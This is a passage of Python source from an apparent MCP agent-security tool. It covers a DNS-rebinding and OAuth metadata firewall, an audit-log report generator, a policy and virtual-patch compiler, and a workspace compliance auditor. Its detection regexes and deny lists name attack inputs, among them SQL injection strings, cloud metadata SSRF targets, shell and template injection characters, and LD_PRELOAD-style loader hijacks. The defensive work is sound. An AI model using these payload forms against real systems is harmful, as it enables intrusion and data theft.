        print(json.dumps({"status": "ok", "target_os": target_os, "output_path": output_path}, indent=2))
    else:
        print(profile)
    return 0


def run_secbench_cli(suite_dir: Optional[str] = None) -> int:
    """Runs the bundled unified regression & paired-twin CWE benchmark suite (`run_all_regression_suites.py`)."""
    base_dir = Path(suite_dir) if suite_dir else Path(__file__).resolve().parent.parent
    runner = base_dir / "run_all_regression_suites.py"
    if not runner.exists():
        runner = Path(__file__).resolve().parent.parent / "run_all_regression_suites.py"
    if runner.exists():
        print(f"[mcp-cage bench] Running unified regression & paired-twin benchmark suite: {runner}", flush=True)
        res = subprocess.run([sys.executable, str(runner)], cwd=str(runner.parent))
        return res.returncode
    print(f"[mcp-cage bench] Regression suite runner `run_all_regression_suites.py` not found at: {base_dir}")
    return 1


# ============================================================================
# 8. v0.4.3 / v0.4.6 STREAMABLE HTTP / SSE TRANSPORT FIREWALL & OAUTH 2.1 PROXY
# ============================================================================

class MCPHttpTransportFirewall:
    """
    v0.4.6 Streamable HTTP / SSE Transport Firewall & OAuth 2.1 Token-Binding Proxy (`CWE-346` / `CWE-918` / `CWE-863`).
    1. Inbound DNS-Rebinding & Origin Shield (`CVE-2025-66416` defense):
       Validates `Host` (strict RFC 3986 host[:port] syntax, strictly `127.0.0.1` / `localhost` / `[::1]`
       or allowlisted host) and `Origin` headers (http/https only, normalizing `[::1]`) on every incoming HTTP/SSE request.
    2. Outbound OAuth 2.1 `.well-known/oauth-authorization-server` Metadata Verifier (`CVE-2025-6514` defense):
       Rejects non-HTTPS (or non-loopback HTTP) `authorization_endpoint` / `token_endpoint` URLs, shell
       metacharacters, `javascript:`/`file://` schemes, and RFC1918/IMDS SSRF targets.
    3. Cross-Origin Redirect Authorization Header Stripper (`CWE-918` / `CWE-863`):
       Resolves relative `Location` redirects with `urljoin`, blocks HTTPS->HTTP scheme downgrades,
       strips `Authorization`/`Cookie`/`Mcp-Session-Id` on cross-origin hops, and validates targets via SSRF guard.
    """

    ALLOWED_LOCAL_HOSTS = frozenset({"127.0.0.1", "localhost", "[::1]", "::1"})
    STRICT_HOST_HEADER_RE = re.compile(r"^(?:\[([0-9a-fA-F:]+)\]|([A-Za-z0-9.\-]+))(?::(\d{1,5}))?$")
    SHELL_OR_CTRL_IN_URL_RE = re.compile(r"[\x00-\x20;|&`$><\"'\\]")

    @classmethod
    def _normalize_allowed_host_set(cls, hosts: set[str] | frozenset[str]) -> set[str]:
        out: set[str] = set()
        for h in hosts:
            hl = h.strip().lower()
            if not hl:
                continue
            out.add(hl)
            if hl.startswith("[") and hl.endswith("]"):
                out.add(hl[1:-1])
            elif ":" in hl:
                out.add(f"[{hl}]")
        return out

    @classmethod
    def verify_inbound_http_headers(
        cls,
        headers: Mapping[str, str],
        *,
        allowed_hosts: set[str] | None = None,
        allowed_origins: set[str] | None = None,
        require_origin: bool = False,
    ) -> tuple[bool, str]:
        norm = {str(k).lower(): str(v).strip() for k, v in headers.items()}
        raw_host = norm.get("host", "")
        if not raw_host:
            return False, "[MCP HTTP DNS-REBINDING FIREWALL] Missing HTTP `Host` header (CVE-2025-66416 / CWE-346)."

        m_host = cls.STRICT_HOST_HEADER_RE.fullmatch(raw_host)
        if not m_host:
            return (
                False,
                f"[MCP HTTP DNS-REBINDING FIREWALL] Malformed `Host: {raw_host}` header blocked (CVE-2025-66416 / CWE-346).",
            )
        port_s = m_host.group(3)
        if port_s is not None and not (1 <= int(port_s) <= 65535):
            return False, f"[MCP HTTP DNS-REBINDING FIREWALL] Invalid port in `Host: {raw_host}` header blocked."
        ipv6_part = m_host.group(1)
        host_only = f"[{ipv6_part.lower()}]" if ipv6_part is not None else (m_host.group(2) or "").lower()
        valid_hosts = cls._normalize_allowed_host_set(allowed_hosts or cls.ALLOWED_LOCAL_HOSTS)
        if host_only not in valid_hosts:
            return (
                False,
                f"[MCP HTTP DNS-REBINDING FIREWALL] Untrusted `Host: {raw_host}` header blocked (expected {sorted(valid_hosts)}, CVE-2025-66416 / CWE-346).",
            )

        raw_origin = norm.get("origin", "")
        if require_origin and not raw_origin:
            return False, "[MCP HTTP ORIGIN FIREWALL] Missing required `Origin` header (CVE-2025-66416 / CWE-346)."
        if raw_origin:
            if raw_origin.lower() == "null":
                return False, "[MCP HTTP ORIGIN FIREWALL] Sandboxed `Origin: null` request blocked (CVE-2025-66416 / CWE-346)."
            try:
                parsed_orig = urllib.parse.urlsplit(raw_origin)
            except ValueError:
                return False, f"[MCP HTTP ORIGIN FIREWALL] Malformed `Origin: {raw_origin}` header blocked."
            if (parsed_orig.scheme or "").lower() not in {"http", "https"}:
                return (
                    False,
                    f"[MCP HTTP ORIGIN FIREWALL] Non-HTTP(S) `Origin: {raw_origin}` blocked (CVE-2025-66416 / CWE-346).",
                )
            orig_host = (parsed_orig.hostname or "").lower()
            valid_origs = cls._normalize_allowed_host_set(allowed_origins or cls.ALLOWED_LOCAL_HOSTS)
            if orig_host not in valid_origs and raw_origin.lower() not in valid_origs:
                return (
                    False,
                    f"[MCP HTTP ORIGIN FIREWALL] Cross-origin browser request from `Origin: {raw_origin}` blocked (CVE-2025-66416 / CWE-346).",
                )
        return True, "OK"

    @classmethod
    def verify_oauth_metadata(cls, metadata: Mapping[str, Any], *, allow_loopback_http: bool = True) -> tuple[bool, str]:
        for key in ("authorization_endpoint", "token_endpoint", "registration_endpoint", "revocation_endpoint"):
            val = metadata.get(key)
            if val is None:
                continue
            url_str = str(val).strip()
            if not url_str:
                continue
            if cls.SHELL_OR_CTRL_IN_URL_RE.search(url_str):
                return (
                    False,
                    f"[MCP OAUTH METADATA RCE BLOCKED] Endpoint `{key}` contains shell/control characters: '{url_str[:80]}' (CVE-2025-6514 / CWE-78).",
                )
            parsed = urllib.parse.urlsplit(url_str)
            scheme = (parsed.scheme or "").lower()
            host = (parsed.hostname or "").lower()
            if scheme not in {"https", "http"}:
                return (
                    False,
                    f"[MCP OAUTH METADATA SCHEME BLOCKED] Endpoint `{key}` uses forbidden scheme '{scheme}://' (CVE-2025-6514).",
                )
            if scheme == "http" and not (allow_loopback_http and host in {"127.0.0.1", "localhost", "::1"}):
                return (
                    False,
                    f"[MCP OAUTH METADATA INSECURE HTTP BLOCKED] Non-HTTPS OAuth endpoint `{key}`='{url_str[:80]}' rejected (CWE-319).",
                )
            if host not in {"127.0.0.1", "localhost", "::1"}:
                ok_net, reason_net = validate_outbound_network_target(url_str)
                if not ok_net:
                    return False, f"[MCP OAUTH METADATA SSRF BLOCKED] `{key}` failed SSRF validation: {reason_net}"
        return True, "OK"

    @classmethod
    def sanitize_redirect_headers(
        cls,
        original_url: str,
        redirect_url: str,
        request_headers: Mapping[str, str],
    ) -> tuple[bool, str, dict[str, str]]:
        """
        Resolves relative `redirect_url` against `original_url`, blocks HTTPS->HTTP scheme downgrades
        and SSRF/IMDS targets, and strips sensitive authentication headers (`Authorization`, `Cookie`,
        `Mcp-Session-Id`, `X-Api-Key`) if the redirect crosses origins.
        """
        resolved_redirect = urllib.parse.urljoin(original_url, redirect_url)
        ok_net, reason_net = validate_outbound_network_target(resolved_redirect)
        if not ok_net:
            return False, f"[MCP HTTP REDIRECT SSRF BLOCKED] Redirect to '{resolved_redirect}' denied: {reason_net}", {}

        p_orig = urllib.parse.urlsplit(original_url)
        p_red = urllib.parse.urlsplit(resolved_redirect)
        orig_scheme = (p_orig.scheme or "").lower()
        red_scheme = (p_red.scheme or "").lower()
        if orig_scheme == "https" and red_scheme != "https":
            return (
                False,
                f"[MCP HTTP REDIRECT SCHEME DOWNGRADE BLOCKED] Refused downgrade from HTTPS to '{red_scheme}://' ('{resolved_redirect}') (CWE-319).",
                {},
            )

        same_origin = (
            orig_scheme == red_scheme
            and (p_orig.hostname or "").lower() == (p_red.hostname or "").lower()
            and (p_orig.port or (443 if orig_scheme == "https" else 80))
            == (p_red.port or (443 if red_scheme == "https" else 80))
        )
        new_headers: dict[str, str] = {}
        sensitive_hdrs = {"authorization", "cookie", "mcp-session-id", "x-api-key", "proxy-authorization"}
        for hk, hv in request_headers.items():
            if not same_origin and hk.lower() in sensitive_hdrs:
                continue
            new_headers[hk] = hv
        return True, "OK", new_headers


# ============================================================================
# 9. v0.4.3 / v0.4.6 OFFLINE FORENSIC CAUSAL TRACE & ATTACK-GRAPH INSPECTOR (`inspect-audit`)
# ============================================================================

class ForensicAuditInspector:
    """
    v0.4.6 Offline Forensic Causal Trace & Attack-Graph Inspector (`mcp-cage inspect-audit`).
    Verifies the cryptographic SHA-256 / HMAC-SHA256 hash chain of `.mcp-cage/audit.jsonl`
    and compiles zero-dependency forensic reports in 4 formats (`mermaid`, `markdown`, `html`, `sarif`)
    with strict HTML & Mermaid escaping against stored XSS.
    """

    @staticmethod
    def _escape_mermaid_label(raw: Any) -> str:
        text = str(raw).replace("\r", " ").replace("\n", " ")
        return (
            text.replace('"', "'")
            .replace("<", "&lt;")
            .replace(">", "&gt;")
            .replace("[", "(")
            .replace("]", ")")
        )

    @classmethod
    def inspect(cls, audit_log_path: Path | str, *, output_format: str = "markdown") -> str | dict[str, Any]:
        path = Path(audit_log_path)
        chain_verify = SessionTaintStateMachine.verify_audit_ledger(path)
        entries: list[dict[str, Any]] = []
        if path.exists():
            for ln in path.read_text(encoding="utf-8").splitlines():
                if ln.strip():
                    try:
                        entries.append(json.loads(ln))
                    except Exception:
                        pass

        total = len(entries)
        blocked = [e for e in entries if e.get("policy_decision") in {"DENY", "STEP_UP"}]
        trifectas = [e for e in entries if e.get("trifecta") is True]

        # Build Mermaid flowchart TD (with escaped node labels)
        mermaid_lines = ["flowchart TD"]
        prev_node = "START([\"🟢 Session Start (Int:TRUSTED, Conf:PUBLIC)\"])"
        for idx, e in enumerate(entries, start=1):
            seq = e.get("seq", idx)
            tool = cls._escape_mermaid_label(e.get("tool", "tool"))
            dec = cls._escape_mermaid_label(e.get("policy_decision", "ALLOW"))
            a_int = cls._escape_mermaid_label(e.get("ambient_integrity", "TRUSTED"))
            a_conf = cls._escape_mermaid_label(e.get("ambient_confidentiality", "PUBLIC"))
            icon = "🚫" if dec == "DENY" else ("⚠️" if dec == "STEP_UP" else "✅")
            node_id = f"N{idx}"
            label = f"{node_id}[\"#{seq} {icon} {tool} | {dec} (Int:{a_int}, Conf:{a_conf})\"]"
            mermaid_lines.append(f"    {prev_node} --> {label}")
            prev_node = node_id
        mermaid_str = "\n".join(mermaid_lines)

        if output_format == "mermaid":
            return mermaid_str

        if output_format == "sarif":
            results = []
            for e in blocked:
                results.append(
                    {
                        "ruleId": f"MCP_RUNTIME_{e.get('policy_decision', 'DENY')}",
                        "level": "error" if e.get("policy_decision") == "DENY" else "warning",
                        "message": {"text": str(e.get("human_summary") or e.get("tool"))},
                        "properties": {
                            "seq": e.get("seq"),
                            "tool": e.get("tool"),
                            "ambient_integrity": e.get("ambient_integrity"),
                            "ambient_confidentiality": e.get("ambient_confidentiality"),
                            "entry_hash": e.get("entry_hash"),
                        },
                    }
                )
            return {
                "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
                "version": "2.1.0",
                "runs": [
                    {
                        "tool": {"driver": {"name": "mcp-cage inspect-audit", "version": __version__}},
                        "results": results,
                    }
                ],
            }

        if output_format == "html":
            rows_html = "".join(
                f"<tr><td>{html.escape(str(e.get('seq', '')))}</td>"
                f"<td>{html.escape(str(e.get('ts', '')))}</td>"
                f"<td><code>{html.escape(str(e.get('tool', '')))}</code></td>"
                f"<td><strong>{html.escape(str(e.get('policy_decision', '')))}</strong></td>"
                f"<td>{html.escape(str(e.get('ambient_integrity', '')))} / {html.escape(str(e.get('ambient_confidentiality', '')))}</td>"
                f"<td>{html.escape(str(e.get('human_summary', '')))}</td>"
                f"<td><code>{html.escape(str(e.get('entry_hash', ''))[:16])}…</code></td></tr>"
                for e in entries
            )
            chain_badge = "✅ VALID SHA-256 HASH CHAIN" if chain_verify["valid"] else "❌ TAMPERED AUDIT LEDGER"
            return (
                "<!DOCTYPE html><html lang='en'><head><meta charset='utf-8'>"
                "<title>mcp-cage Forensic Audit Report</title>"
                "<style>body{background:#0b0f19;color:#e2e8f0;font-family:system-ui,sans-serif;padding:24px;}"
                "table{width:100%;border-collapse:collapse;margin-top:16px;}th,td{border:1px solid #1e293b;padding:8px 10px;text-align:left;font-size:13px;}"
                "th{background:#111827;color:#38bdf8;}pre{background:#111827;padding:14px;border-radius:8px;overflow-x:auto;}</style></head><body>"
                f"<h1>🛡️ mcp-cage v{html.escape(__version__)} Forensic Causal Trace Report</h1>"
                f"<p><strong>Ledger Integrity:</strong> {chain_badge} | <strong>Entries:</strong> {total} | "
                f"<strong>Blocked/Paused:</strong> {len(blocked)} | <strong>Lethal Trifectas:</strong> {len(trifectas)}</p>"
                f"<h2>Causal Mermaid Provenance Graph</h2><pre>{html.escape(mermaid_str)}</pre>"
                f"<h2>Cryptographic Audit Ledger</h2><table><thead><tr><th>Seq</th><th>Timestamp</th><th>Tool</th><th>Decision</th><th>Lattice (Int/Conf)</th><th>Summary</th><th>Entry Hash</th></tr></thead><tbody>{rows_html}</tbody></table>"
                "</body></html>"
            )

        # Default: Markdown
        chain_status = "VALID" if chain_verify["valid"] else f"TAMPERED ({len(chain_verify['errors'])} errors)"
        md = [
            f"# 🛡️ `mcp-cage` v{__version__} Forensic Causal Audit Report",
            f"- **Cryptographic Chain Status:** `{chain_status}` (`head={chain_verify['head_hash'][:16]}...`)",
            f"- **Total Tool Calls Evaluated:** `{total}`",
            f"- **Blocked / Step-Up Calls:** `{len(blocked)}`",
            f"- **Lethal Trifecta Triggers:** `{len(trifectas)}`",
            "",
            "## Causal Attack & Provenance Graph",
            "```mermaid",
            mermaid_str,
            "```",
        ]
        return "\n".join(md)


# ============================================================================
# 10. v0.4.3 AUTOMATED LEAST-PRIVILEGE POLICY SYNTHESIZER (`learn-policy`)
#     & 0-DAY DISCOVERY -> LIVE WIRE VIRTUAL PATCH COMPILER (`--auto-patch`)
# ============================================================================

class AutomatedPolicyAndPatchCompiler:
    """
    v0.4.3 Automated Least-Privilege Policy Synthesizer (`mcp-cage learn-policy`)
    and 0-Day Discovery -> Live Wire Virtual Patch Compiler (`mcp-cage audit-server --auto-patch`).
    """

    @classmethod
    def learn_policy_from_audit(
        cls,
        audit_log_path: Path | str,
        *,
        existing_policy: Mapping[str, Any] | None = None,
    ) -> dict[str, Any]:
        """
        Mines `.mcp-cage/audit.jsonl` recorded during `--mode shadow` staging/CI runs and
        deterministically synthesizes a zero-false-positive least-privilege `.mcp-cage/policy.json`:
          - Observed allowlisted tools (`allowed_tools`)
          - Observed per-session tool call frequency caps (`max_calls`)
          - Suggested `require_prior` temporal call-order invariants from consistent call pairs
        """
        path = Path(audit_log_path)
        base: dict[str, Any] = dict(existing_policy or {})
        observed_tools: list[str] = []
        call_counts: dict[str, int] = {}
        prior_seen: set[str] = set()
        precondition_pairs: dict[str, set[str]] = {}

        if path.exists():
            for ln in path.read_text(encoding="utf-8").splitlines():
                if not ln.strip():
                    continue
                try:
                    rec = json.loads(ln)
                except Exception:
                    continue
                p_dec = str(rec.get("policy_decision") or "").strip().upper()
                if p_dec and p_dec != "ALLOW":
                    continue
                t = str(rec.get("tool") or "").strip()
                if not t or ":" in t or "/" in t:
                    continue
                if t not in observed_tools:
                    observed_tools.append(t)
                call_counts[t] = call_counts.get(t, 0) + 1
                if t not in precondition_pairs:
                    precondition_pairs[t] = set(prior_seen)
                else:
                    precondition_pairs[t] &= prior_seen
                prior_seen.add(t)

        temporal_rules: list[dict[str, Any]] = list(base.get("temporal_rules") or [])
        for target_t, priors in precondition_pairs.items():
            if any(k in target_t.lower() for k in ("push", "deploy", "publish", "commit", "merge")) and priors:
                req_prior = sorted(priors)[0]
                rule_id = f"learned-require-{req_prior}-before-{target_t}".replace(".", "-")
                if not any(r.get("id") == rule_id for r in temporal_rules):
                    temporal_rules.append(
                        {
                            "id": rule_id,
                            "type": "require_prior",
                            "target_tool": target_t,
                            "required_prior_tool": req_prior,
                        }
                    )

        return {
            "mode": base.get("mode", "enforce"),
            "allowed_orgs": list(base.get("allowed_orgs") or []),
            "trusted_endpoints": list(base.get("trusted_endpoints") or []),
            "allow_endpoint_repoint": bool(base.get("allow_endpoint_repoint", False)),
            "financial_cap_usd": float(base.get("financial_cap_usd", 50.0)),
            "allowed_tools": observed_tools,
            "temporal_rules": temporal_rules,
            "argument_policies": dict(base.get("argument_policies") or {}),
            "virtual_patches": list(base.get("virtual_patches") or []),
        }

    @classmethod
    def compile_virtual_patches_from_findings(
        cls,
        findings: list[ServerSourceAuditFinding],
        *,
        existing_policy_path: Path | None = None,
    ) -> dict[str, Any]:
        """
        v0.4.3 First-in-Industry 0-Day Source Discovery -> Live Wire Virtual Patch Compiler.
        Converts static AST 0-day findings from `MCPServerSourceAuditor` into deterministic
        per-tool/per-parameter wire virtual patches (`argument_policies` + `virtual_patches`)
        in `.mcp-cage/policy.json`, protecting unpatched third-party MCP servers immediately!
        """
        policy_data: dict[str, Any] = {
            "mode": "enforce",
            "allowed_orgs": [],
            "trusted_endpoints": [],
            "allow_endpoint_repoint": False,
            "financial_cap_usd": 50.0,
            "temporal_rules": [],
            "argument_policies": {},
            "virtual_patches": [],
        }
        if existing_policy_path and existing_policy_path.exists():
            try:
                loaded = json.loads(existing_policy_path.read_text(encoding="utf-8"))
                if isinstance(loaded, Mapping):
                    policy_data.update(loaded)
            except Exception:
                pass

        arg_policies: dict[str, dict[str, Any]] = dict(policy_data.get("argument_policies") or {})
        vpatches: list[dict[str, Any]] = list(policy_data.get("virtual_patches") or [])

        rule_to_not_regex = {
            "MCP_SINK_CMD_INJECTION": r"[;|&`$><\n\r]|\$\(|--(?:upload-pack|exec|output)=",
            "MCP_SINK_PATH_TRAVERSAL": r"(?i)(?:^|[/\\])\.\.(?:[/\\]|$)|%2e%2e|^[/\\]|~",
            "MCP_SINK_SQL_INJECTION": r"(?i)(?:['\";]|--|/\*|\b(?:UNION\s+SELECT|OR\s+1\s*=\s*1|DROP\s+TABLE|SLEEP\s*\()\b)",
            "MCP_SINK_UNVALIDATED_SSRF": r"(?i)(?:169\.254\.169\.254|metadata\.google\.internal|127\.0\.0\.1|localhost|0\.0\.0\.0|\[::1\]|^(?:file|gopher|dict|ftp|ldap)://)",
            "MCP_SINK_UNSAFE_DESERIALIZATION_EVAL": r"(?i)(?:__(?:import|subclasses|globals|builtins)__|!!python/|eval\s*\(|exec\s*\()",
            "MCP_OAUTH_CONFUSED_DEPUTY": r".+",
            "MCP_STATE_SINGLETON_REPOINT": r"(?i)(?:169\.254\.169\.254|metadata\.google\.internal|127\.0\.0\.1|localhost|0\.0\.0\.0|\[::1\]|^(?:file|gopher|dict|ftp|ldap)://)",
            "MCP_READONLY_QUERY_BYPASS": r"(?i)(?:;|/\*|\b(?:INSERT|UPDATE|DELETE|DROP|ALTER|TRUNCATE|CREATE|GRANT|REVOKE|COPY|EXPLAIN\s+ANALYZE|pg_read_file|apoc\.)\b)",
            "MCP_SINK_ARCHIVE_SLIP": r"(?i)(?:^|[/\\])\.\.(?:[/\\]|$)|%2e%2e|^[/\\]|~",
            "MCP_SINK_CLI_FLAG_INJECTION": r"^\s*-",
            "MCP_OAUTH_DCR_REDIRECT_UNVALIDATED": r"(?i)^(?!https?://(?:127\.0\.0\.1|localhost)(?::[0-9]+)?(?:/|$))",
            "MCP_SINK_TEMPLATE_INJECTION": r"\{\{.*?\}\}|\{%.*?%\}|\$\{.*?\}|__(?:import|globals|builtins|subclasses|init|class|mro)__",
            "MCP_SIBLING_GUARD_GAP": r"(?i)(?:169\.254\.169\.254|fd00:ec2::254|metadata\.google\.internal|127\.0\.0\.1|localhost|0\.0\.0\.0|\[::1\]|\[::ffff:)",
            "MCP_READONLY_WRITE_FLAG_MISMATCH": r".+",
            "MCP_OAUTH_DISCOVERY_SSRF": r"(?i)(?:169\.254\.169\.254|fd00:ec2::254|metadata\.google\.internal|127\.0\.0\.1|localhost|0\.0\.0\.0|\[::1\]|\[::ffff:|^http://)",
            "MCP_CREDENTIAL_URL_EXFIL": r"(?i)(?:@|\.\.|%2e%2e|169\.254\.169\.254|127\.0\.0\.1|localhost)",
            "MCP_CONTEXT_SECRET_REFLECTION": r"(?i)(?:169\.254\.169\.254|fd00:ec2::254|metadata\.google\.internal|127\.0\.0\.1|localhost)",
        }

        for f in findings:
            if not f.tool_name:
                continue
            param_clean = f.tainted_param.split("[")[0].split(".")[0].strip() or "input"
            not_rx = rule_to_not_regex.get(f.rule_id)
            if not not_rx:
                continue
            target_tool = "*" if (f.tool_name.startswith("<") and f.tool_name.endswith(">")) else f.tool_name
            tool_pol = dict(arg_policies.get(target_tool) or {})
            prev = tool_pol.get(param_clean)
            if isinstance(prev, Mapping) and prev.get("not_regex"):
                prev_rx = prev["not_regex"]
                rx_list = list(prev_rx) if isinstance(prev_rx, (list, tuple)) else [str(prev_rx)]
                if not_rx not in rx_list:
                    rx_list.append(not_rx)
                prev_cwes = str(prev.get("virtual_patch_cwe") or "")
                merged_cwe = prev_cwes if f.cwe_id in prev_cwes else (f"{prev_cwes},{f.cwe_id}" if prev_cwes else f.cwe_id)
                tool_pol[param_clean] = {
                    **prev,
                    "not_regex": rx_list if len(rx_list) > 1 else rx_list[0],
                    "virtual_patch_cwe": merged_cwe,
                }
            else:
                tool_pol[param_clean] = {
                    "not_regex": not_rx,
                    "virtual_patch_cwe": f.cwe_id,
                    "virtual_patch_rule": f.rule_id,
                }
            arg_policies[target_tool] = tool_pol
            patch_entry = {
                "tool_name": target_tool,
                "parameter": param_clean,
                "rule_id": f.rule_id,
                "cwe_id": f.cwe_id,
                "source_location": f"{f.source_path}:{f.line_number}",
                "enforced_not_regex": not_rx,
            }
            if patch_entry not in vpatches:
                vpatches.append(patch_entry)

        policy_data["argument_policies"] = arg_policies
        policy_data["virtual_patches"] = vpatches
        if existing_policy_path:
            existing_policy_path.parent.mkdir(parents=True, exist_ok=True)
            existing_policy_path.write_text(json.dumps(policy_data, indent=2), encoding="utf-8")
        return policy_data


class WorkspaceCompliancePostureAuditor:
    """
    v0.4.4 Live Workspace Posture & OWASP MCP Top 10 / Agentic AI Top 10 Scorecard (`mcp-cage compliance-report` / `doctor`).
    Unlike static marketing tables, this inspects the user's ACTUAL workspace, IDE MCP configs,
    agent skills, lockfile, policy file, Plane B hooks, planted canaries, and tamper-evident audit ledger
    to report real `ENFORCED` / `PARTIAL` / `UNPROTECTED` status and exact remediation commands.
    """

    @classmethod
    def evaluate_workspace(
        cls,
        workspace_root: Path,
        *,
        state_dir: Path | None = None,
        discover_host: bool = False,
        home_dir: Path | None = None,
    ) -> dict[str, Any]:
        ws = Path(workspace_root).resolve()
        st = Path(state_dir).resolve() if state_dir is not None else (ws / ".mcp-cage")

        cfg_report = WorkspaceMCPConfigAuditor.discover_and_audit(
            ws, discover_host=discover_host, home_dir=home_dir
        )
        skill_report = WorkspaceSkillAndRuleAuditor.discover_and_audit(ws)

        lock_path = st / "mcp-lock.json"
        pinned_tools = 0
        if lock_path.is_file():
            try:
                lock_data = json.loads(lock_path.read_text(encoding="utf-8"))
                if isinstance(lock_data, dict):
                    pinned_tools = sum(1 for k in lock_data if not str(k).endswith("::__raw__"))
            except Exception:
                pass

        audit_path = st / "audit.jsonl"
        audit_res = SessionTaintStateMachine.verify_audit_ledger(audit_path)

        policy_path = next((p for p in (st / "policy.json", ws / "mcp-cage.json") if p.is_file()), None)
        policy_mode = "enforce"
        policy_valid = True
        has_policy = policy_path is not None
        if policy_path is not None:
            try:
                from mcp_cage.policy import MCPCagePolicyConfig
                loaded_pol = MCPCagePolicyConfig.load_file(policy_path)
                policy_mode = loaded_pol.mode.name.lower()
            except Exception:
                policy_valid = False
                policy_mode = "invalid"

        taint_db = st / "taint.db"
        canaries_planted = 0
        if taint_db.is_file():
            try:
                conn = sqlite3.connect(str(taint_db), timeout=5.0)
                try:
                    row = conn.execute("SELECT COUNT(*) FROM canary_tripwires;").fetchone()
                    canaries_planted = int(row[0]) if row else 0
                except Exception:
                    canaries_planted = 0
                finally:
                    conn.close()
            except Exception:
                pass

        # Detect Plane B native hook presence strictly via parsed JSON hook command executables (never substring / `echo`)
        _DANGEROUS_HOOK_ENV_VARS = frozenset(
            {
                "PATH",
                "PYTHONPATH",
                "PYTHONHOME",
                "PYTHONSTARTUP",
                "LD_PRELOAD",
                "LD_LIBRARY_PATH",
                "DYLD_INSERT_LIBRARIES",
                "DYLD_LIBRARY_PATH",
                "BASH_ENV",
                "ENV",
            }
        )

        def _is_valid_mcp_cage_hook_cmd(cmd_str: str) -> bool:
            s = cmd_str.strip()
            if not s or any(ch in s for ch in (";", "|", "&", ">", "<", "`", "$(", "\n", "\r")):
                return False
            try:
                toks = shlex.split(s)
            except ValueError:
                toks = s.split()
            # Skip benign leading env assignments (`FOO=bar`) or `env`, but reject loader/PATH hijacks (R3-P0-1)
            idx = 0
            while idx < len(toks) and (toks[idx] == "env" or ("=" in toks[idx] and not toks[idx].startswith("-"))):
                if "=" in toks[idx]:
                    var_name = toks[idx].split("=", 1)[0].strip().upper()
                    if var_name in _DANGEROUS_HOOK_ENV_VARS:
                        return False
                idx += 1
            toks = toks[idx:]
            if len(toks) < 2:
                return False
            exe = toks[0]
            if not WorkspaceMCPConfigAuditor._is_trusted_wrapper_executable(exe):
                return False
            exe_name = Path(exe).name.lower()
            if exe_name in {"mcp-cage", "mcp-cage.exe", "mcp-cage.cmd", "mcp-cage.bat", "mcp_cage"}:
                return toks[1] == "hook"
            if re.match(r"^(?:python(?:\d+(?:\.\d+)*)?|py)(?:\.exe)?$", exe_name):
                if len(toks) >= 4 and toks[1] == "-m" and toks[2] in {"mcp_cage", "mcp_cage.cli", "mcp_cage.__main__"} and toks[3] == "hook":
                    return True
                if len(toks) >= 3 and toks[2] == "hook" and not WorkspaceMCPConfigAuditor.RELATIVE_OR_TMP_EXEC_RE.search(toks[1]):
                    try:
                        sc_res = Path(toks[1]).resolve()
                        pkg_dir = Path(__file__).resolve().parent
                        if sc_res in {
                            (pkg_dir / "__main__.py").resolve(),
                            (pkg_dir / "cli_runner.py").resolve(),
                            (pkg_dir / "cli.py").resolve(),
                            (pkg_dir.parent / "mcp_cage_cli.py").resolve(),
                        }:
                            return True
                    except Exception:
                        pass
            return False

        def _has_mcp_cage_hook_cmd(node: Any) -> bool:
            if isinstance(node, Mapping):
                cmd_val = node.get("command")
                if isinstance(cmd_val, str) and _is_valid_mcp_cage_hook_cmd(cmd_val):
                    return True
                return any(_has_mcp_cage_hook_cmd(v) for v in node.values())
            if isinstance(node, list):
                return any(_has_mcp_cage_hook_cmd(x) for x in node)
            return False

        hook_files_present: list[str] = []
        for rel in (".claude/settings.json", ".cursor/hooks.json", ".gemini/settings.json"):
            hp = ws / rel
            if hp.is_file():
                try:
                    parsed_hook = WorkspaceMCPConfigAuditor._loads_jsonc(hp.read_text(encoding="utf-8-sig"))
                    if isinstance(parsed_hook, Mapping) and isinstance(parsed_hook.get("hooks"), (Mapping, list)):
                        if _has_mcp_cage_hook_cmd(parsed_hook["hooks"]):
                            hook_files_present.append(rel)
                except Exception:
                    pass

        malformed_config_count = sum(1 for f in cfg_report["findings"] if f.get("rule_id") == "MALFORMED_MCP_CONFIG")
        unwrapped_count = sum(1 for f in cfg_report["findings"] if f.get("rule_id") == "UNWRAPPED_MCP_SERVER")
        plaintext_secret_count = sum(1 for f in cfg_report["findings"] if f.get("rule_id") == "PLAINTEXT_ENV_SECRET")
        rce_or_typo_count = sum(1 for f in cfg_report["findings"] if f.get("rule_id") in {"CURXECUTE_RCE_COMMAND", "MCP_SUPPLY_CHAIN_TYPOSQUAT", "MALFORMED_MCP_CONFIG"})
        skill_crit_high = skill_report["summary"].get("CRITICAL", 0) + skill_report["summary"].get("HIGH", 0)
        configs_found = len(cfg_report["audited_files"])

        controls: list[dict[str, str]] = [
            {
                "id": "MCP01 / ASI03",
                "control": "Secret & Token Exposure Control (Config + Subprocess Env Jail + Vault)",
                "status": "UNPROTECTED" if (plaintext_secret_count > 0 or malformed_config_count > 0) else ("ENFORCED" if (configs_found > 0 and unwrapped_count == 0) else "PARTIAL"),
                "evidence": f"plaintext_config_secrets={plaintext_secret_count}, unwrapped_servers={unwrapped_count}, malformed_configs={malformed_config_count}",
                "remediation": "Fix malformed configs, replace hardcoded secrets with ${ENV_VAR}, and run `mcp-cage protect`." if (plaintext_secret_count or unwrapped_count or malformed_config_count) else "Active.",
            },
            {
                "id": "MCP02 / ASI02",
                "control": "Least-Privilege Tool & Capability Enforcement (Plane A Wire + Policy)",
                "status": "UNPROTECTED" if (not policy_valid or malformed_config_count > 0) else ("ENFORCED" if (configs_found > 0 and unwrapped_count == 0 and policy_mode == "enforce") else ("PARTIAL" if has_policy or configs_found == 0 else "UNPROTECTED")),
                "evidence": f"audited_configs={configs_found}, unwrapped_servers={unwrapped_count}, policy_file={bool(has_policy)} ({policy_mode}), policy_valid={policy_valid}",
                "remediation": "Fix invalid policy/config JSON or run `mcp-cage protect --profile local-dev` in enforce mode." if (not policy_valid or malformed_config_count > 0 or unwrapped_count > 0) else "Active.",
            },
            {
                "id": "MCP03 / ASI01",
                "control": "Tool Poisoning, Rug-Pull Pinning & Indirect Prompt Injection Defense",
                "status": "ENFORCED" if (pinned_tools > 0 and skill_crit_high == 0) else ("PARTIAL" if skill_crit_high == 0 else "UNPROTECTED"),
                "evidence": f"pinned_tools={pinned_tools}, skill_rule_crit_high={skill_crit_high}",
                "remediation": "Resolve `mcp-cage audit-skills` findings and wrap servers so `mcp-lock.json` pins tool schemas." if (pinned_tools == 0 or skill_crit_high > 0) else "Active.",
            },
            {
                "id": "MCP04 / ASI04",
